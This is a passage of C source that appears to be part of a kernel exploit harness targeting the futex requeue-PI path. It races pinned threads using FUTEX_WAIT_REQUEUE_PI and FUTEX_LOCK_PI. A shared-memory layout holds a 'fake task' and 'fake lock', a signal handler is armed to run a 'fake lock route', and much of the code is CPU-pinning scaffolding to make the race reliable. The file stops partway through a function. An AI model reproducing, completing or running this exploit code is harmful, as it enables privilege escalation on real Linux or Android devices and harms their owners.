#include "common.h"

uint32_t f_wait;
uint32_t f_pi_target;
uint32_t f_pi_chain;
uint32_t f_pi_sanitize;
atomic_int route_waiter_core;
atomic_int route_waiter_pin_ready;
atomic_int route_waiter_pin_errno;
atomic_int route_consumer_pin_ready;
atomic_int route_consumer_pin_errno;
static atomic_int route_consumer_tid;
atomic_int route_placement_error;
atomic_int waiter_ready;
atomic_int waiter_waiting;
atomic_int sanitize_ready;
atomic_int owner_started;
atomic_int owner_chain_done;
atomic_int pi_owner_tid;
atomic_int route_done;
atomic_int waiter_tid;
atomic_int punch_consume_go;
atomic_int punch_consume_stop;
atomic_int consumer_calls;
atomic_int consumer_success;
atomic_int consumer_walk_us;
atomic_int main_route_delay_usec;
atomic_int pipe_prepare_request;
atomic_int pipe_prepare_done;
atomic_int consumer_nice_val;
int memfd_leak;

#if RMG_DIAG_DYNAMIC_BIG_ROLES
int rmg_diag_pi_dynamic_helper_cpu = -1;
int rmg_diag_pi_dynamic_consumer_cpu = -1;
#endif

#ifndef RMG_DIAG_WAITER_CORE
#define RMG_DIAG_WAITER_CORE (-1)
#endif
#ifndef RMG_DIAG_CONSUMER_CORE
#define RMG_DIAG_CONSUMER_CORE CONSUMER_CORE
#endif

#if RMG_DIAG_PI_STRICT_PLACEMENT && \
    (RMG_DIAG_WAITER_CORE != RMG_DIAG_COW_WAITER_CPU || \
     RMG_DIAG_CONSUMER_CORE != RMG_DIAG_COW_CONSUMER_CPU)
#error "strict PI placement role CPUs must match the PI waiter/consumer CPUs"
#endif

#if RMG_DIAG_STRICT_ROLE_PLACEMENT
static unsigned long long rmg_diag_strict_affinity_mask64(
    const cpu_set_t *mask) {
  unsigned long long bits = 0;
  for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++) {
    if (CPU_ISSET(cpu, mask))
      bits |= 1ULL << cpu;
  }
  return bits;
}

static int rmg_diag_pin_exact_cpu(int core, const char *role) {
  cpu_set_t requested, effective;
  CPU_ZERO(&requested);
  CPU_ZERO(&effective);
  if (core < 0 || core >= CPU_SETSIZE) {
    errno = EINVAL;
    pr_error("RMG_COW_CPU_PIN role=%s requested=%d invalid_cpu=1\n",
             role, core);
    return 0;
  }

  CPU_SET(core, &requested);
  errno = 0;
  int pin_ret = sched_setaffinity(0, sizeof(requested), &requested);
  int pin_errno = pin_ret == 0 ? 0 : errno;
  errno = 0;
  int effective_ret = sched_getaffinity(0, sizeof(effective), &effective);
  int effective_errno = effective_ret == 0 ? 0 : errno;
  int current_cpu = sched_getcpu();
  int effective_count = 0;
  if (effective_ret == 0) {
    for (int cpu = 0; cpu < CPU_SETSIZE; cpu++)
      effective_count += CPU_ISSET(cpu, &effective) ? 1 : 0;
  }
  unsigned long long effective_bits = effective_ret == 0
      ? rmg_diag_strict_affinity_mask64(&effective) : 0;
  int verified = pin_ret == 0 && effective_ret == 0 &&
                 effective_count == 1 && CPU_ISSET(core, &effective) &&
                 current_cpu == core;
  pr_info("RMG_COW_CPU_PIN role=%s requested=%d set=%d/%d "
          "effective=%016llx/%d current=%d verified=%d\n",
          role, core, pin_ret, pin_errno, effective_bits, effective_errno,
          current_cpu, verified);
  if (!verified) {
    errno = pin_errno ? pin_errno :
            effective_errno ? effective_errno : EINVAL;
    return 0;
  }
  return 1;
}

static int rmg_diag_widen_and_pin_exact_cpu(int core, const char *role) {
  cpu_set_t all_cpus, allowed;
  memset(&all_cpus, 0xff, sizeof(all_cpus));
  CPU_ZERO(&allowed);
  errno = 0;
  int widen_ret = sched_setaffinity(0, sizeof(all_cpus), &all_cpus);
  int widen_errno = widen_ret == 0 ? 0 : errno;
  errno = 0;
  int allowed_ret = widen_ret == 0
      ? sched_getaffinity(0, sizeof(allowed), &allowed) : -1;
  int allowed_errno = allowed_ret == 0 ? 0 :
                      widen_ret != 0 ? widen_errno : errno;
  unsigned long long allowed_bits = allowed_ret == 0
      ? rmg_diag_strict_affinity_mask64(&allowed) : 0;
  int target_allowed = allowed_ret == 0 && core >= 0 &&
                       core < CPU_SETSIZE && CPU_ISSET(core, &allowed);
  pr_info("RMG_COW_CPU_WIDEN role=%s result=%d/%d allowed=%016llx/%d "
          "target=%d target_allowed=%d\n",
          role, widen_ret, widen_errno, allowed_bits, allowed_errno, core,
          target_allowed);
  if (!target_allowed) {
    errno = allowed_errno ? allowed_errno : ENODEV;
    return 0;
  }
  return rmg_diag_pin_exact_cpu(core, role);
}

static void rmg_diag_record_placement_error(int error) {
  if (error <= 0)
    error = EINVAL;
  int expected = 0;
  atomic_compare_exchange_strong(&route_placement_error, &expected, error);
}

#if RMG_DIAG_PI_STRICT_PLACEMENT || RMG_PI_DYNAMIC_ROLE_PLACEMENT
struct rmg_diag_role_pin_probe {
  int cpu;
  const char *role;
  int verified;
  int error;
};

static int rmg_diag_pi_select_big_roles(const cpu_set_t *allowed,
                                       int before_trigger,
                                       int *helper_cpu,
                                       int *consumer_cpu) {
#if RMG_PI_DYNAMIC_ROLE_PLACEMENT
  const int waiter = RMG_PI_ROUTE_WAITER_CPU;
  int selected_helper = __atomic_load_n(&rmg_diag_pi_dynamic_helper_cpu,
                                        __ATOMIC_ACQUIRE);
  int selected_consumer = __atomic_load_n(&rmg_diag_pi_dynamic_consumer_cpu,
                                          __ATOMIC_ACQUIRE);

  if (before_trigger) {
    /* The consumer is already running on its selected CPU by this point.
     * Refresh only the helper; if the consumer role disappeared, fail closed
     * rather than changing a live worker's affinity contract. */
    int consumer_tid = atomic_load_explicit(&route_consumer_tid,
                                             memory_order_acquire);
    cpu_set_t consumer_live_mask;
    CPU_ZERO(&consumer_live_mask);
    errno = 0;
    int consumer_affinity_ret = consumer_tid > 0
        ? sched_getaffinity(consumer_tid, sizeof(consumer_live_mask),
                            &consumer_live_mask)
        : -1;
    int consumer_affinity_errno = consumer_affinity_ret == 0 ? 0 :
        consumer_tid > 0 ? errno : ESRCH;
    int consumer_live_count = 0;
    if (consumer_affinity_ret == 0) {
      for (int cpu = 0; cpu < CPU_SETSIZE; cpu++)
        consumer_live_count += CPU_ISSET(cpu, &consumer_live_mask) ? 1 : 0;
    }
    int consumer_live_exact = consumer_affinity_ret == 0 &&
        consumer_live_count == 1 && selected_consumer >= 0 &&
        selected_consumer < CPU_SETSIZE &&
        CPU_ISSET(selected_consumer, &consumer_live_mask);
    if (selected_consumer < 0 || selected_consumer == waiter ||
        selected_consumer >= CPU_SETSIZE ||
        !CPU_ISSET(selected_consumer, allowed) || !consumer_live_exact) {
      pr_warning("RMG_PI_DYNAMIC_ROLE_SELECT consumer-unavailable=1 "
                 "helper=%d consumer=%d consumer_tid=%d "
                 "consumer_affinity=%d/%d consumer_mask=%016llx "
                 "allowed=%016llx valid=0\n",
                 selected_helper, selected_consumer, consumer_tid,
                 consumer_affinity_ret, consumer_affinity_errno,
                 rmg_diag_strict_affinity_mask64(&consumer_live_mask),
                 rmg_diag_strict_affinity_mask64(allowed));
      *helper_cpu = selected_helper;
      *consumer_cpu = selected_consumer;
      return 0;
    }
    if (selected_helper >= 0 && selected_helper != waiter &&
        selected_helper != selected_consumer &&
        CPU_ISSET(selected_helper, allowed)) {
      *helper_cpu = selected_helper;
      *consumer_cpu = selected_consumer;
      pr_info("RMG_PI_DYNAMIC_ROLE_SELECT reused=1 helper=%d consumer=%d "
              "allowed=%016llx valid=1\n",
              selected_helper, selected_consumer,
              rmg_diag_strict_affinity_mask64(allowed));
      return 1;
    }

    static const int helper_candidates[] = {4, 5, 6};
    for (size_t i = 0;
         i < sizeof(helper_candidates) / sizeof(helper_candidates[0]); i++) {
      int candidate_helper = helper_candidates[i];
      if (candidate_helper == waiter ||
          candidate_helper == selected_consumer ||
          !CPU_ISSET(candidate_helper, allowed))
        continue;
      __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu,
                       candidate_helper, __ATOMIC_RELEASE);
      *helper_cpu = candidate_helper;
      *consumer_cpu = selected_consumer;
      pr_info("RMG_PI_DYNAMIC_ROLE_SELECT refreshed_helper=1 "
              "old_helper=%d helper=%d consumer=%d allowed=%016llx valid=1\n",
              selected_helper, candidate_helper, selected_consumer,
              rmg_diag_strict_affinity_mask64(allowed));
      return 1;
    }
    pr_warning("RMG_PI_DYNAMIC_ROLE_SELECT helper-unavailable=1 "
               "helper=%d consumer=%d allowed=%016llx valid=0\n",
               selected_helper, selected_consumer,
               rmg_diag_strict_affinity_mask64(allowed));
    *helper_cpu = selected_helper;
    *consumer_cpu = selected_consumer;
    return 0;
  }

  if (selected_helper >= 0 && selected_consumer >= 0 &&
      selected_helper != waiter && selected_consumer != waiter &&
      selected_helper != selected_consumer &&
      CPU_ISSET(selected_helper, allowed) &&
      CPU_ISSET(selected_consumer, allowed)) {
    *helper_cpu = selected_helper;
    *consumer_cpu = selected_consumer;
    pr_info("RMG_PI_DYNAMIC_ROLE_SELECT reused=1 helper=%d consumer=%d "
            "allowed=%016llx valid=1\n",
            selected_helper, selected_consumer,
            rmg_diag_strict_affinity_mask64(allowed));
    return 1;
  }

  static const int role_pairs[][2] = {
      {RMG_PI_ROUTE_HELPER_CPU, RMG_PI_ROUTE_CONSUMER_CPU},
      {4, 6}, {5, 6}, {4, 5}, {6, 5}, {5, 4}, {6, 4},
  };
  for (size_t i = 0; i < sizeof(role_pairs) / sizeof(role_pairs[0]); i++) {
    int candidate_helper = role_pairs[i][0];
    int candidate_consumer = role_pairs[i][1];
    if (candidate_helper == waiter || candidate_consumer == waiter ||
        candidate_helper == candidate_consumer ||
        !CPU_ISSET(candidate_helper, allowed) ||
        !CPU_ISSET(candidate_consumer, allowed))
      continue;
    __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu,
                     candidate_helper, __ATOMIC_RELEASE);
    __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu,
                     candidate_consumer, __ATOMIC_RELEASE);
    *helper_cpu = candidate_helper;
    *consumer_cpu = candidate_consumer;
    pr_info("RMG_PI_DYNAMIC_ROLE_SELECT reused=0 helper=%d consumer=%d "
            "allowed=%016llx valid=1\n",
            candidate_helper, candidate_consumer,
            rmg_diag_strict_affinity_mask64(allowed));
    return 1;
  }
  *helper_cpu = -1;
  *consumer_cpu = -1;
  pr_warning("RMG_PI_DYNAMIC_ROLE_SELECT reused=0 helper=-1 consumer=-1 "
             "allowed=%016llx valid=0 need_two_distinct_cpus_from_4_6\n",
             rmg_diag_strict_affinity_mask64(allowed));
  return 0;
#elif RMG_DIAG_PI_DYNAMIC_BIG_ROLES
  int selected_helper = __atomic_load_n(&rmg_diag_pi_dynamic_helper_cpu,
                                        __ATOMIC_ACQUIRE);
  int selected_consumer = __atomic_load_n(&rmg_diag_pi_dynamic_consumer_cpu,
                                          __ATOMIC_ACQUIRE);
  if (selected_helper >= 0 || selected_consumer >= 0) {
    if (before_trigger && selected_helper >= 0 && selected_consumer >= 0 &&
        CPU_ISSET(selected_consumer, allowed) &&
        !CPU_ISSET(selected_helper, allowed)) {
      static const int helper_candidates[] = {4, 5, 6};
      for (size_t i = 0;
           i < sizeof(helper_candidates) / sizeof(helper_candidates[0]);
           i++) {
        int candidate_helper = helper_candidates[i];
        if (candidate_helper == selected_consumer ||
            !CPU_ISSET(candidate_helper, allowed))
          continue;
        int previous_helper = selected_helper;
        __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu,
                         candidate_helper, __ATOMIC_RELEASE);
        selected_helper = candidate_helper;
        pr_info("RMG_PI_DYNAMIC_ROLE_SELECT refreshed_helper=1 old_helper=%d "
                "helper=%d consumer=%d allowed=%016llx valid=1\n",
                previous_helper, selected_helper,
                selected_consumer,
                rmg_diag_strict_affinity_mask64(allowed));
        break;
      }
    }
    *helper_cpu = selected_helper;
    *consumer_cpu = selected_consumer;
    int selected_allowed = selected_helper >= 0 && selected_consumer >= 0 &&
        selected_helper != selected_consumer &&
        CPU_ISSET(selected_helper, allowed) &&
        CPU_ISSET(selected_consumer, allowed);
    pr_info("RMG_PI_DYNAMIC_ROLE_SELECT reused=1 helper=%d consumer=%d "
            "allowed=%016llx valid=%d\n",
            selected_helper, selected_consumer,
            rmg_diag_strict_affinity_mask64(allowed), selected_allowed);
    return selected_allowed;
  }

  /* Prefer consumer CPU6 for comparison with the earlier PI run, then use
   * whichever second core among 4-6 remains in the effective mask. */
  static const int role_pairs[][2] = {
      {4, 6}, {5, 6}, {4, 5}, {6, 5}, {5, 4}, {6, 4},
  };
  for (size_t i = 0; i < sizeof(role_pairs) / sizeof(role_pairs[0]); i++) {
    int candidate_helper = role_pairs[i][0];
    int candidate_consumer = role_pairs[i][1];
    if (!CPU_ISSET(candidate_helper, allowed) ||
        !CPU_ISSET(candidate_consumer, allowed))
      continue;
    __atomic_store_n(&rmg_diag_pi_dynamic_consumer_cpu,
                     candidate_consumer, __ATOMIC_RELEASE);
    __atomic_store_n(&rmg_diag_pi_dynamic_helper_cpu,
                     candidate_helper, __ATOMIC_RELEASE);
    *helper_cpu = candidate_helper;
    *consumer_cpu = candidate_consumer;
    pr_info("RMG_PI_DYNAMIC_ROLE_SELECT reused=0 helper=%d consumer=%d "
            "allowed=%016llx valid=1\n",
            candidate_helper, candidate_consumer,
            rmg_diag_strict_affinity_mask64(allowed));
    return 1;
  }

  *helper_cpu = -1;
  *consumer_cpu = -1;
  pr_warning("RMG_PI_DYNAMIC_ROLE_SELECT reused=0 helper=-1 consumer=-1 "
             "allowed=%016llx valid=0 need_two_cpus_from_4_6\n",
             rmg_diag_strict_affinity_mask64(allowed));
  return 0;
#else
  (void)allowed;
  *helper_cpu = RMG_PI_ROLE_HELPER_BASE_CPU;
  *consumer_cpu = RMG_PI_ROLE_CONSUMER_BASE_CPU;
  return 1;
#endif
}

static void *rmg_diag_role_pin_probe_thread(void *arg) {
  struct rmg_diag_role_pin_probe *probe = arg;
  errno = 0;
  probe->verified = rmg_diag_widen_and_pin_exact_cpu(probe->cpu,
                                                      probe->role);
  probe->error = probe->verified ? 0 : (errno ? errno : EINVAL);
  return NULL;
}

static int rmg_diag_pi_role_preflight(int before_trigger) {
  cpu_set_t inherited, all_cpus, allowed, restored;
  CPU_ZERO(&inherited);
  memset(&all_cpus, 0xff, sizeof(all_cpus));
  CPU_ZERO(&allowed);
  CPU_ZERO(&restored);

  errno = 0;
  int inherited_ret = sched_getaffinity(0, sizeof(inherited), &inherited);
  int inherited_errno = inherited_ret == 0 ? 0 : errno;
  if (inherited_ret != 0) {
    pr_warning("strict PI CPU preflight cannot read inherited mask errno=%d\n",
               inherited_errno);
    return 0;
  }

  errno = 0;
  int widen_ret = sched_setaffinity(0, sizeof(all_cpus), &all_cpus);
  int widen_errno = widen_ret == 0 ? 0 : errno;
  errno = 0;
  int allowed_ret = widen_ret == 0
      ? sched_getaffinity(0, sizeof(allowed), &allowed) : -1;
  int allowed_errno = allowed_ret == 0 ? 0 :
                      widen_ret != 0 ? widen_errno : errno;
  unsigned long long inherited_bits =
      rmg_diag_strict_affinity_mask64(&inherited);
  unsigned long long allowed_bits = allowed_ret == 0
      ? rmg_diag_strict_affinity_mask64(&allowed) : 0;
  int helper_cpu = RMG_PI_ROLE_HELPER_BASE_CPU;
  int consumer_cpu = RMG_PI_ROLE_CONSUMER_BASE_CPU;
  int big_roles_ready = allowed_ret == 0 &&
      rmg_diag_pi_select_big_roles(&allowed, before_trigger,
                                   &helper_cpu, &consumer_cpu);
#if RMG_DIAG_PI_DYNAMIC_BIG_ROLES || RMG_PI_DYNAMIC_ROLE_PLACEMENT
  if (allowed_ret != 0) {
    helper_cpu = -1;
    consumer_cpu = -1;
  }
#endif

  struct rmg_diag_role_pin_probe probes[] = {
      {RMG_PI_ROLE_WAITER_CPU, "preflight_waiter", 0, 0},
#if !RMG_PI_DYNAMIC_ROLE_PLACEMENT
      {RMG_DIAG_COW_OBSERVER_CPU, "preflight_observer", 0, 0},
#endif
      {helper_cpu, "preflight_mprotect_helper", 0, 0},
      {consumer_cpu, "preflight_consumer", 0, 0},
  };
  int roles_allowed = allowed_ret == 0 && big_roles_ready;
  int role_tests_passed = allowed_ret == 0 && big_roles_ready;
  for (size_t i = 0; i < sizeof(probes) / sizeof(probes[0]); i++) {
    int role_allowed = allowed_ret == 0 && probes[i].cpu >= 0 &&
                       probes[i].cpu < CPU_SETSIZE &&
                       CPU_ISSET(probes[i].cpu, &allowed);
    if (!role_allowed) {
      roles_allowed = 0;
      role_tests_passed = 0;
      pr_warning("RMG_PI_CPU_ROLE_PREFLIGHT role=%s cpu=%d allowed=%d\n",
                 probes[i].role, probes[i].cpu, role_allowed);
      continue;
    }

    pthread_t thread;
    int create_ret = pthread_create(&thread, NULL,
                                    rmg_diag_role_pin_probe_thread,
                                    &probes[i]);
    if (create_ret != 0) {
      probes[i].error = create_ret;
      role_tests_passed = 0;
      pr_warning("RMG_PI_CPU_ROLE_PREFLIGHT role=%s cpu=%d "
                 "create_errno=%d\n",
                 probes[i].role, probes[i].cpu, create_ret);
      continue;
    }
    int join_ret = pthread_join(thread, NULL);
    if (join_ret != 0 || !probes[i].verified) {
      if (join_ret != 0)
        probes[i].error = join_ret;
      role_tests_passed = 0;
      pr_warning("RMG_PI_CPU_ROLE_PREFLIGHT role=%s cpu=%d "
                 "verified=%d error=%d join=%d\n",
                 probes[i].role, probes[i].cpu, probes[i].verified,
                 probes[i].error, join_ret);
    }
  }

  errno = 0;
  int restore_ret = sched_setaffinity(0, sizeof(inherited), &inherited);
  int restore_errno = restore_ret == 0 ? 0 : errno;
  errno = 0;
  int restored_ret = sched_getaffinity(0, sizeof(restored), &restored);
  int restored_errno = restored_ret == 0 ? 0 : errno;
  int restored_matches = restore_ret == 0 && restored_ret == 0;
  if (restored_matches) {
    for (int cpu = 0; cpu < CPU_SETSIZE; cpu++) {
      if (CPU_ISSET(cpu, &inherited) != CPU_ISSET(cpu, &restored)) {
        restored_matches = 0;
        break;
      }
    }
  }
  unsigned long long restored_bits = restored_ret == 0
      ? rmg_diag_strict_affinity_mask64(&restored) : 0;
  int passed = allowed_ret == 0 && roles_allowed && role_tests_passed &&
               restored_matches;
  pr_info("RMG_PI_CPU_PREFLIGHT inherited=%016llx allowed=%016llx "
          "allowed_errno=%d roles_allowed=%d role_tests=%d "
          "restore=%d/%d verify=%d/%d restored=%016llx match=%d "
          "pass=%d\n",
          inherited_bits, allowed_bits, allowed_errno, roles_allowed,
          role_tests_passed, restore_ret, restore_errno, restored_ret,
          restored_errno, restored_bits, restored_matches, passed);
  return passed;
}
#endif
#endif

#if RMG_DIAG_WAITER_CORE >= 0
#if !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER || \
    !defined(RMG_DIAG_COW_CONSUMER_AFFINITY) || \
    !RMG_DIAG_COW_CONSUMER_AFFINITY || \
    !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
    !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
    !RMG_DIAG_UCLAMP_TRIGGER_ONLY
#error "fixed waiter affinity requires guarded PI/uclamp COW tracing"
#endif
#endif
#if RMG_DIAG_CONSUMER_CORE != CONSUMER_CORE && \
    (!defined(RMG_DIAG_COW_CONSUMER_AFFINITY) || \
     !RMG_DIAG_COW_CONSUMER_AFFINITY)
#error "fixed consumer affinity requires the guarded consumer affinity diagnostic"
#endif

#if defined(RMG_DIAG_COW_PARENT_AFFINITY_ONLY) && \
    RMG_DIAG_COW_PARENT_AFFINITY_ONLY
#if !defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY || \
    !defined(RMG_DIAG_COW_REQUIRE_CPUS_67) || \
    !RMG_DIAG_COW_REQUIRE_CPUS_67
#error "parent-affinity-only diagnostics require COW-only CPU 6/7 guard mode"
#endif
#endif

/* Shared memory for cross-process waiter32 communication.
 * Layout mirrors waiter32.c's SHM_* offsets. */
#define W32_SHM_STATE         0x000
#define W32_SHM_WAITER_PID    0x004
#define W32_SHM_FUTEX_RET     0x008
#define W32_SHM_SOCK_FD       0x00c
#define W32_SHM_FAKE_TASK     0x010
#define W32_SHM_FAKE_LOCK     0x018
#define W32_SHM_PRIO          0x020
#define W32_SHM_CORE          0x024
#define W32_SHM_OWNER_STARTED 0x028
#define W32_SHM_OWNER_CHAIN   0x02c
#define W32_SHM_F_WAIT        0x100
#define W32_SHM_F_PI_TARGET   0x200
#define W32_SHM_F_PI_CHAIN    0x300
#define W32_SHM_SIZE          0x1000

static volatile uint8_t *w32_shm;
static int w32_shm_fd = -1;
static pid_t w32_pid;
static int w32_stream_pair[2] = {-1, -1};

static inline uint32_t w32_r32(int off) {
    return __atomic_load_n((volatile uint32_t *)(w32_shm + off),
                           __ATOMIC_ACQUIRE);
}
static inline void w32_w32(int off, uint32_t v) {
    __atomic_store_n((volatile uint32_t *)(w32_shm + off), v,
                     __ATOMIC_RELEASE);
}
static inline void w32_w64(int off, uint64_t v) {
    __atomic_store_n((volatile uint32_t *)(w32_shm + off),
                     (uint32_t)(v & 0xffffffff), __ATOMIC_RELEASE);
    __atomic_store_n((volatile uint32_t *)(w32_shm + off + 4),
                     (uint32_t)(v >> 32), __ATOMIC_RELEASE);
}

/* Pointers to the shared-memory futex words (used by owner_thread
 * and the CMP_REQUEUE_PI call in the main thread). */
static uint32_t *w32_f_wait;
static uint32_t *w32_f_pi_target;
static uint32_t *w32_f_pi_chain;

void *sanitize_holder_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  futex_op(&f_pi_sanitize, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&sanitize_ready, 1);
  while (atomic_load(&sanitize_ready) == 1) {
    usleep(5000);
  }
  futex_op(&f_pi_sanitize, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  return NULL;
}

atomic_int route_in_handler;
atomic_int ghost_bug_armed;
atomic_int waiter_futex_returned;

static void noop_signal_handler(int sig) { (void)sig; }

static void ghost_usr1_handler(int sig) {
  (void)sig;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("readiness-signal-handler-entry",
                      (unsigned long long)syscall(SYS_gettid),
                      (unsigned long long)atomic_load(&waiter_tid));
#endif
  if (atomic_load(&waiter_futex_returned))
    return;
  if (!atomic_load(&ghost_bug_armed))
    return;
  atomic_store(&route_in_handler, 1);
  {
    static const char go[] = "[HANDLER] overlay route start\n";
    syscall(SYS_write, 2, go, sizeof(go) - 1);
  }
  if (getenv("READINESS_PAUSE"))
    do_readiness_pause_route();
  else
    do_pselect_fake_lock_route();
  {
    static const char done[] = "[HANDLER] overlay route done\n";
    syscall(SYS_write, 2, done, sizeof(done) - 1);
  }
}

void *waiter_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  int selected_core = RMG_PI_ROLE_WAITER_CPU;
  int pin_ok = rmg_diag_pin_exact_cpu(selected_core, "waiter");
  int pin_errno = pin_ok ? 0 : (errno ? errno : EINVAL);
  atomic_store(&route_waiter_core, pin_ok ? selected_core : -1);
  atomic_store(&route_waiter_pin_errno, pin_errno);
  atomic_store_explicit(&route_waiter_pin_ready, 1, memory_order_release);
  if (!pin_ok) {
    rmg_diag_record_placement_error(pin_errno);
    return NULL;
  }
#else
  int requested_core = CORE;
#if RMG_DIAG_WAITER_CORE >= 0
  requested_core = RMG_DIAG_WAITER_CORE;
#endif
  int selected_core = pin_to_core_ex(requested_core, -1);
  atomic_store(&route_waiter_core, selected_core);
#if RMG_DIAG_WAITER_CORE >= 0
  pr_info("RMG_DIAG_WAITER_PIN requested=%d selected=%d sched_cpu=%d\n",
          requested_core, selected_core, sched_getcpu());
#endif
#endif

  sigset_t blocked;
  sigfillset(&blocked);
  sigdelset(&blocked, SIGUSR1);
  sigdelset(&blocked, SIGUSR2);
  pthread_sigmask(SIG_SETMASK, &blocked, NULL);

  int tid = (int)syscall(SYS_gettid);
  atomic_store(&waiter_tid, tid);

  if (futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_error("waiter lock chain errno=%d\n", errno);
  }

  atomic_store(&waiter_ready, 1);
  while (!atomic_load(&owner_started)) {
    usleep(1000);
  }

  struct timespec timeout;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
  timeout.tv_sec += ROUTE_WAIT_SECONDS;

  atomic_store(&waiter_waiting, 1);
  futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);
  atomic_store(&waiter_futex_returned, 1);

  if (!atomic_load(&route_in_handler)) {
    if (getenv("READINESS_PAUSE"))
      do_readiness_pause_route();
    else
      do_pselect_fake_lock_route();
  }
  atomic_store(&route_done, 1);

  futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  while (!atomic_load(&owner_chain_done)) {
    usleep(1000);
  }
  return NULL;
}

#if defined(RMG_DIAG_COW_CONSUMER_AFFINITY) && \
    RMG_DIAG_COW_CONSUMER_AFFINITY && !RMG_DIAG_STRICT_ROLE_PLACEMENT
#if !defined(RMG_DIAG_COW_TRACE) || !RMG_DIAG_COW_TRACE || \
    !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
    !RMG_DIAG_PASSIVE_COW_OBSERVER || \
    ((!defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY) && \
     (!defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
      !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
      !RMG_DIAG_UCLAMP_TRIGGER_ONLY))
#error "consumer affinity diagnostic requires COW-only or guarded PI mode with passive COW tracing"
#endif
static unsigned long long rmg_diag_consumer_affinity_mask64(
    const cpu_set_t *mask) {
  unsigned long long bits = 0;
  for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++) {
    if (CPU_ISSET(cpu, mask))
      bits |= 1ULL << cpu;
  }
  return bits;
}

static void rmg_diag_log_consumer_affinity(const char *phase,
                                           int requested, int avoid) {
  cpu_set_t mask;
  CPU_ZERO(&mask);
  errno = 0;
  int ret = sched_getaffinity(0, sizeof(mask), &mask);
  int saved_errno = ret == 0 ? 0 : errno;
  pr_info("COW_CONSUMER_AFFINITY phase=%s tid=%ld requested=%d avoid=%d "
          "sched_cpu=%d getaffinity=%d errno=%d mask=%016llx\n",
          phase, (long)syscall(SYS_gettid), requested, avoid, sched_getcpu(),
          ret, saved_errno,
          ret == 0 ? rmg_diag_consumer_affinity_mask64(&mask) : 0);
}

static int rmg_diag_pin_consumer_with_allowed_affinity(size_t requested,
                                                        int avoid) {
  int requested_core = (int)requested;
  rmg_diag_log_consumer_affinity("before-widen", requested_core, avoid);

  cpu_set_t all_cpus;
  memset(&all_cpus, 0xff, sizeof(all_cpus));
  errno = 0;
  int widen_ret = sched_setaffinity(0, sizeof(all_cpus), &all_cpus);
  int widen_errno = widen_ret == 0 ? 0 : errno;
  pr_info("COW_CONSUMER_AFFINITY_WIDEN tid=%ld result=%d errno=%d\n",
          (long)syscall(SYS_gettid), widen_ret, widen_errno);
  rmg_diag_log_consumer_affinity("after-widen", requested_core, avoid);

  int pinned = pin_to_core_ex(requested, avoid);
  rmg_diag_log_consumer_affinity("after-pin", requested_core, avoid);
  pr_info("COW_CONSUMER_PIN requested=%d avoid=%d selected=%d\n",
          requested_core, avoid, pinned);
  return pinned;
}
#endif

/* owner_thread for the waiter32 path: uses shared-memory futex words. */
void *owner_thread_w32(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();

  long lock_target = futex_op(w32_f_pi_target, FUTEX_LOCK_PI, 0, NULL,
                              NULL, 0);
  if (lock_target != 0) {
    pr_error("owner lock target errno=%d\n", errno);
  }

  /* Tell waiter32 that the owner holds f_pi_target */
  w32_w32(W32_SHM_OWNER_STARTED, 1);
  atomic_store(&owner_started, 1);

  /* Lock the chain -- blocks until waiter32 unlocks it after futex return */
  futex_op(w32_f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  w32_w32(W32_SHM_OWNER_CHAIN, 1);
  atomic_store(&owner_chain_done, 1);

  for (;;) {
    sleep(1);
  }
}

void *owner_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  int tid = (int)syscall(SYS_gettid);
  atomic_store_explicit(&pi_owner_tid, tid, memory_order_release);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text("pi-owner-thread", tid, 0,
                           "target=owner-chain,op=FUTEX_LOCK_PI");
#endif
  pr_info("pi-owner thread tid=%d target=owner-chain\n", tid);

  long lock_target = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (lock_target != 0) {
    pr_error("owner lock target errno=%d\n", errno);
  }

  while (!atomic_load(&waiter_ready)) {
    usleep(1000);
  }

  atomic_store(&owner_started, 1);
#if RMG_DIAG_PI_FUTEX_CALL_TRACE
  int owner_tid = (int)syscall(SYS_gettid);
  pr_info("pi-futex call=owner-chain phase=enter tid=%d uaddr=%p\n",
          owner_tid, (void *)&f_pi_chain);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text(
      "pi-futex-owner-enter", owner_tid,
      (unsigned long long)(uintptr_t)&f_pi_chain,
      "call=owner-chain,op=FUTEX_LOCK_PI,phase=enter");
#endif
  errno = 0;
  long chain_ret = futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  int chain_errno = errno;
